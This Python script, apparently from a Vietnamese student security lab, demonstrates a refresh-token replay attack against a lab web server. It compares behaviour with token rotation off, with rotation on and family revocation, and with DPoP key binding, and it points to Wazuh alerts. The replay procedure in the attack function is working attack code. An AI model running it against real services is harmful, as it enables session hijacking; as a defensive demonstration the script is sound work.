#!/usr/bin/env python3
"""KB3b — Refresh Token Reuse Attack (chạy trên Kali).

Mô phỏng kịch bản: kẻ tấn công đánh cắp refresh token cookie (qua XSS, Referer leak,
hoặc phương thức khác) rồi dùng nó từ máy Kali để lấy access token mới.

Luồng tấn công:
  1. Đăng nhập → lấy refresh_token cookie (đóng vai nạn nhân)
  2. Nạn nhân dùng refresh (POST /auth/refresh) → nhận refresh token MỚI (khi TOKEN_ROTATION=on)
  3. Kẻ tấn công dùng refresh token CŨ (đã bị xoay) → phát lại

Before (TOKEN_ROTATION=off): refresh token không xoay vòng → kẻ tấn công dùng lại thành công,
                              không phát hiện được. Cả hai bên cùng dùng chung một token.
After  (TOKEN_ROTATION=on):  refresh token dùng một lần:
                              - Nạn nhân refresh → token xoay thành token mới
                              - Kẻ tấn công dùng token CŨ → server phát hiện reuse
                              - Server khai tử TOÀN BỘ family → cả nạn nhân lẫn kẻ tấn công
                                đều mất quyền, log refresh_reuse
                              - Wazuh rule cảnh báo
DPoP   (--dpop, khi DPOP=on): access + refresh token gắn với KHÓA của client (cnf.jkt, RFC 9449).
                              Nạn nhân giữ khóa riêng; mọi login/refresh phải kèm proof ký bằng khóa đó.
                              Kẻ tấn công cắp được COOKIE nhưng KHÔNG có khóa:
                              - Phát lại cookie mà không có proof → server từ chối ở bước kiểm proof,
                                TRƯỚC cả bước khai tử family → kẻ tấn công bị chặn
                              - Nạn nhân KHÔNG bị ảnh hưởng (khác rotation-only: family không bị khai tử)
                              → Cookie bị lộ trở nên vô dụng nếu không kèm khóa.

    # Before / rotation-only (DPOP=off): không cần --dpop
    python3 kb3b_refresh_reuse.py --target https://192.168.50.30 --insecure
    # After có DPoP (DPOP=on): bắt buộc --dpop, cần PyJWT + cryptography trên Kali
    python3 kb3b_refresh_reuse.py --target https://192.168.50.30 --insecure --dpop
    python3 kb3b_refresh_reuse.py --target https://192.168.50.30 --insecure --user bao --pass iloveyou
"""

import argparse
import json
import ssl
import sys
import time
import urllib.error
import urllib.request
from http.cookiejar import CookieJar
from pathlib import Path

RED = "\033[91m"
GREEN = "\033[92m"
YELLOW = "\033[93m"
CYAN = "\033[96m"
BOLD = "\033[1m"
RESET = "\033[0m"


def load_dpop_key():
    """Sinh một khóa DPoP (EC P-256) cho nạn nhân. Import common/dpop.py ở gốc repo.

    Chỉ gọi khi --dpop. Cần PyJWT + cryptography (common/dpop.py dùng), không phải stdlib."""
    repo_root = Path(__file__).resolve().parent.parent
    if str(repo_root) not in sys.path:
        sys.path.insert(0, str(repo_root))
    try:
        from common.dpop import DPoPKey
    except ImportError as exc:
        print(f"{RED}--dpop cần PyJWT + cryptography (common/dpop.py):{RESET}")
        print(f"{RED}  pip install pyjwt cryptography     ({exc}){RESET}")
        sys.exit(1)
    return DPoPKey.generate()


def _dpop_header(key, method: str, url: str, access_token: str | None = None) -> dict[str, str]:
    """Header DPoP cho một request (rỗng nếu không có khóa = không bật DPoP)."""
    if key is None:
        return {}
    return {"DPoP": key.make_proof(method, url, access_token=access_token)}


def do_login(target: str, username: str, password: str, ctx: ssl.SSLContext | None, key=None) -> tuple[str, str]:
    """POST /auth/login → (access_token, refresh_cookie). key != None: kèm DPoP proof."""
    body = json.dumps({"username": username, "password": password}).encode()
    headers = {"Content-Type": "application/json", **_dpop_header(key, "POST", f"{target}/auth/login")}
    req = urllib.request.Request(f"{target}/auth/login", data=body, headers=headers)
    cj = CookieJar()
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj), urllib.request.HTTPSHandler(context=ctx))
    with opener.open(req, timeout=10) as resp:
        data = json.loads(resp.read())
    access_token = data["access_token"]
    refresh_cookie = None
    for cookie in cj:
        if cookie.name == "refresh_token":
            refresh_cookie = cookie.value
            break
    if not refresh_cookie:
        raise RuntimeError("Không nhận được refresh_token cookie từ server")
    return access_token, refresh_cookie


def do_refresh(
    target: str, refresh_cookie: str, ctx: ssl.SSLContext | None, label: str, key=None
) -> tuple[int, str | None, str | None]:
    """POST /auth/refresh với cookie → (status_code, new_access_token, new_refresh_cookie).

    key != None: kèm DPoP proof ký bằng khóa đó. key None khi DPOP=on = không có proof → server từ chối.
    Trả (status, None, None) nếu thất bại (401).
    """
    req = urllib.request.Request(
        f"{target}/auth/refresh",
        data=b"",
        headers={
            "Content-Type": "application/json",
            "Cookie": f"refresh_token={refresh_cookie}",
            **_dpop_header(key, "POST", f"{target}/auth/refresh"),
        },
        method="POST",
    )
    try:
        # Dùng CookieJar riêng để bắt Set-Cookie mới
        cj = CookieJar()
        opener = urllib.request.build_opener(
            urllib.request.HTTPCookieProcessor(cj),
            urllib.request.HTTPSHandler(context=ctx),
        )
        with opener.open(req, timeout=10) as resp:
            data = json.loads(resp.read())
            new_access = data.get("access_token")
            new_refresh = None
            for cookie in cj:
                if cookie.name == "refresh_token":
                    new_refresh = cookie.value
                    break
            return resp.status, new_access, new_refresh
    except urllib.error.HTTPError as exc:
        return exc.code, None, None


def do_me(target: str, access_token: str, ctx: ssl.SSLContext | None, key=None) -> tuple[int, dict | None]:
    """GET /api/me → (status, user_data). key != None: scheme DPoP + proof gắn access token (ath)."""
    url = f"{target}/api/me"
    scheme = "DPoP" if key is not None else "Bearer"
    headers = {"Authorization": f"{scheme} {access_token}", **_dpop_header(key, "GET", url, access_token)}
    req = urllib.request.Request(url, headers=headers)
    try:
        with urllib.request.urlopen(req, context=ctx, timeout=10) as resp:
            return resp.status, json.loads(resp.read())
    except urllib.error.HTTPError as exc:
        return exc.code, None


def attacker_without_key(
    target: str, stolen_refresh: str, victim_refresh: str | None, ctx: ssl.SSLContext | None, victim_key
) -> int:
    """Nhánh DPoP: kẻ tấn công có cookie nhưng KHÔNG có khóa. Trả status3 của lần phát lại."""
    print(f"\n{CYAN}[Bước 3] Kẻ tấn công phát lại refresh cookie CŨ — nhưng KHÔNG có khóa DPoP...{RESET}")
    print(f"  {YELLOW}Dùng cookie: {stolen_refresh[:30]}… (không kèm proof vì không có khóa riêng){RESET}")

    # key=None: không gửi header DPoP. Server bật DPOP sẽ từ chối ở bước kiểm proof.
    status3, _, _ = do_refresh(target, stolen_refresh, ctx, "attacker", key=None)

    if status3 == 401:
        print(f"  {GREEN}{BOLD}401 Unauthorized — BỊ CHẶN!{RESET}")
        print(f"  {GREEN}  Server từ chối ở bước kiểm DPoP proof: cookie không gắn khóa của kẻ tấn công.{RESET}")
        print(f"  {GREEN}  Việc này xảy ra TRƯỚC bước khai tử family → nạn nhân không bị ảnh hưởng.{RESET}")

        if victim_refresh:
            print(f"\n{CYAN}[Bước 4] Kiểm chứng: nạn nhân (có khóa) vẫn dùng được bình thường...{RESET}")
            status4, _, _ = do_refresh(target, victim_refresh, ctx, "nạn nhân", key=victim_key)
            if status4 == 200:
                print(f"  {GREEN}200 OK — Nạn nhân refresh bình thường. Family KHÔNG bị khai tử.{RESET}")
                print(f"  {GREEN}  → Khác rotation-only: DPoP chặn kẻ tấn công mà không làm nạn nhân mất phiên.{RESET}")
            else:
                print(f"  {YELLOW}{status4} — Nạn nhân cũng bị chặn (kiểm lại TOKEN_ROTATION/khóa).{RESET}")
    elif status3 == 200:
        print(f"  {RED}{BOLD}200 OK — KHÔNG mong đợi khi DPOP=on!{RESET}")
        print(f"  {RED}  Cookie bị lộ vẫn dùng được mà không cần khóa → kiểm lại cờ DPOP trên server.{RESET}")
    else:
        print(f"  {YELLOW}{status3} — Trạng thái không mong đợi.{RESET}")
    return status3


def attack(target: str, username: str, password: str, insecure: bool, dpop: bool = False) -> None:
    ctx = ssl._create_unverified_context() if insecure else None
    victim_key = load_dpop_key() if dpop else None

    print(f"{CYAN}{BOLD}[*] KB3b — Refresh Token Reuse Attack{RESET}")
    print(f"    Target : {target}")
    print(f"    User   : {username}")
    print(f"    DPoP   : {'on (nạn nhân giữ khóa riêng)' if dpop else 'off'}")
    print()

    # ──────────────────────────────────────────────
    # Bước 1: Đăng nhập (đóng vai nạn nhân)
    # ──────────────────────────────────────────────
    print(f"{CYAN}[Bước 1] Nạn nhân đăng nhập...{RESET}")
    try:
        victim_access, original_refresh = do_login(target, username, password, ctx, key=victim_key)
    except Exception as exc:
        print(f"  {RED}Đăng nhập thất bại: {exc}{RESET}")
        sys.exit(1)

    print(f"  {GREEN}Access token  : {victim_access[:30]}…{RESET}")
    print(f"  {GREEN}Refresh cookie: {original_refresh[:30]}…{RESET}")

    # Kẻ tấn công "đánh cắp" refresh cookie tại thời điểm này
    stolen_refresh = original_refresh
    print(f"\n  {YELLOW}→ Kẻ tấn công đánh cắp refresh cookie (qua XSS/Referer/malware){RESET}")
    print(f"  {YELLOW}  Stolen: {stolen_refresh[:30]}…{RESET}")

    time.sleep(1)

    # ──────────────────────────────────────────────
    # Bước 2: Nạn nhân refresh (đổi token mới)
    # ──────────────────────────────────────────────
    print(f"\n{CYAN}[Bước 2] Nạn nhân sử dụng refresh (bình thường)...{RESET}")
    status2, victim_new_access, victim_new_refresh = do_refresh(target, original_refresh, ctx, "nạn nhân", key=victim_key)

    if status2 == 200:
        print(f"  {GREEN}200 OK — Nhận access token mới: {victim_new_access[:30]}…{RESET}")
        if victim_new_refresh and victim_new_refresh != original_refresh:
            print(f"  {GREEN}Refresh cookie ĐÃ XẢY RA ROTATION (token mới): {victim_new_refresh[:30]}…{RESET}")
            print(f"  {YELLOW}  → Token cũ đã hết hiệu lực (nếu TOKEN_ROTATION=on){RESET}")
        else:
            print(f"  {YELLOW}  → Refresh cookie KHÔNG ĐỔI (TOKEN_ROTATION=off, Before profile){RESET}")
    else:
        print(f"  {RED}{status2} — Refresh thất bại{RESET}")

    time.sleep(1)

    # DPoP: kẻ tấn công không có khóa → chặn ở bước kiểm proof, nạn nhân không bị ảnh hưởng.
    if dpop:
        status3 = attacker_without_key(target, stolen_refresh, victim_new_refresh or original_refresh, ctx, victim_key)
        print(f"\n{'═' * 60}")
        if status3 == 401:
            print(f"{GREEN}{BOLD}KẾT QUẢ: SAU (After + DPoP) — Tấn công BỊ CHẶN{RESET}")
            print(f"  • DPOP=on → token gắn với khóa client (cnf.jkt), cookie bị lộ là chưa đủ")
            print(f"  • Kẻ tấn công không có khóa → proof không hợp lệ → 401 ở bước kiểm proof")
            print(f"  • Family KHÔNG bị khai tử → nạn nhân vẫn dùng bình thường (không thiệt hại kèm)")
        else:
            print(f"{RED}{BOLD}KẾT QUẢ: KHÔNG như mong đợi (status={status3}) — kiểm lại cờ DPOP{RESET}")
        print(f"{'═' * 60}")
        print(f"  → Kiểm tra Wazuh: GET/POST từ kẻ tấn công nhận 401; nạn nhân không có refresh_reuse")
        return

    # ──────────────────────────────────────────────
    # Bước 3: Kẻ tấn công phát lại token CŨ (đã bị đánh cắp)
    # ──────────────────────────────────────────────
    print(f"\n{CYAN}[Bước 3] Kẻ tấn công phát lại refresh token CŨ (từ Kali)...{RESET}")
    print(f"  {YELLOW}Dùng token: {stolen_refresh[:30]}…{RESET}")

    status3, attacker_access, attacker_refresh = do_refresh(target, stolen_refresh, ctx, "attacker")

    if status3 == 200:
        print(f"  {RED}{BOLD}200 OK — REUSE THÀNH CÔNG! Kẻ tấn công lấy được access token!{RESET}")
        print(f"  {RED}  Access: {attacker_access[:30]}…{RESET}")
        print(f"\n  {RED}{BOLD}⚠ LỖ HỔNG: TOKEN_ROTATION=off → không phát hiện reuse{RESET}")
        print(f"  {RED}  Cả nạn nhân lẫn kẻ tấn công đều có token hợp lệ{RESET}")

        # Kiểm chứng: dùng token ăn cắp gọi /api/me
        print(f"\n{CYAN}[Bước 4] Kiểm chứng: kẻ tấn công dùng access token gọi /api/me...{RESET}")
        me_status, me_data = do_me(target, attacker_access, ctx)
        if me_status == 200 and me_data:
            print(f"  {RED}{BOLD}200 OK — Kẻ tấn công xem được thông tin nạn nhân:{RESET}")
            print(f"    username : {me_data.get('username', '?')}")
            print(f"    role     : {me_data.get('role', '?')}")
            print(f"    full_name: {me_data.get('full_name', '?')}")
            print(f"    email    : {me_data.get('email', '?')}")
        else:
            print(f"  {YELLOW}{me_status} — Không truy cập được (token bị thu hồi?){RESET}")

    elif status3 == 401:
        print(f"  {GREEN}{BOLD}401 Unauthorized — REUSE BỊ CHẶN!{RESET}")
        print(f"  {GREEN}  Server đã phát hiện refresh token reuse{RESET}")
        print(f"  {GREEN}  → Family bị khai tử (revoke toàn bộ){RESET}")

        # Kiểm chứng: nạn nhân cũng mất quyền
        print(f"\n{CYAN}[Bước 4] Kiểm chứng: token mới của nạn nhân cũng bị thu hồi...{RESET}")
        if victim_new_access:
            me_status, _ = do_me(target, victim_new_access, ctx)
            if me_status == 401:
                print(f"  {GREEN}401 — Đúng! Cả family bị khai tử, nạn nhân phải đăng nhập lại{RESET}")
            elif me_status == 200:
                print(f"  {YELLOW}200 — Token nạn nhân vẫn dùng được (access token chưa hết hạn?){RESET}")
                print(f"  {YELLOW}  Chú ý: access token TTL=5min, family revoke chỉ chặn refresh mới{RESET}")
            else:
                print(f"  {YELLOW}{me_status} — Không rõ{RESET}")

        # Kiểm chứng: nạn nhân refresh lần nữa cũng bị chặn
        if victim_new_refresh:
            print(f"\n{CYAN}[Bước 5] Kiểm chứng: nạn nhân refresh lần nữa...{RESET}")
            status5, _, _ = do_refresh(target, victim_new_refresh, ctx, "nạn nhân lần 2")
            if status5 == 401:
                print(f"  {GREEN}401 — Family đã bị khai tử, không refresh được nữa{RESET}")
            else:
                print(f"  {YELLOW}{status5}{RESET}")
    else:
        print(f"  {RED}{status3} — Lỗi không mong đợi{RESET}")

    # Tóm tắt
    print(f"\n{'═' * 60}")
    if status3 == 200:
        print(f"{RED}{BOLD}KẾT QUẢ: TRƯỚC (Before) — Tấn công THÀNH CÔNG{RESET}")
        print(f"  • TOKEN_ROTATION=off → refresh token dùng lại được")
        print(f"  • Không ghi refresh_reuse → Wazuh không biết")
        print(f"  • Kẻ tấn công dùng được token vô thời hạn (đến khi hết TTL 1 ngày)")
    elif status3 == 401:
        print(f"{GREEN}{BOLD}KẾT QUẢ: SAU (After) — Tấn công BỊ CHẶN{RESET}")
        print(f"  • TOKEN_ROTATION=on → phát hiện reuse, khai tử family")
        print(f"  • Ghi refresh_reuse → Wazuh rule cảnh báo")
        print(f"  • Nạn nhân phải đăng nhập lại (bất tiện nhưng an toàn)")
    print(f"{'═' * 60}")
    print(f"  → Kiểm tra Wazuh: log_type=behavior, event_type=refresh_reuse")


def main(argv: list[str] | None = None) -> int:
    parser = argparse.ArgumentParser(description="KB3b refresh token reuse (lab đồ án).")
    parser.add_argument("--target", default="https://192.168.50.30", help="URL gốc")
    parser.add_argument("--user", default="trang", help="username (mặc định: trang)")
    parser.add_argument("--pass", dest="password", default="123456", help="password (mặc định: 123456)")
    parser.add_argument("--insecure", action="store_true", help="bỏ qua cert tự ký")
    parser.add_argument("--dpop", action="store_true", help="server đang bật DPOP=on: nạn nhân ký proof, kẻ tấn công không có khóa")
    args = parser.parse_args(argv)

    target = args.target.rstrip("/")
    attack(target, args.user, args.password, args.insecure, dpop=args.dpop)
    return 0


if __name__ == "__main__":
    sys.exit(main())
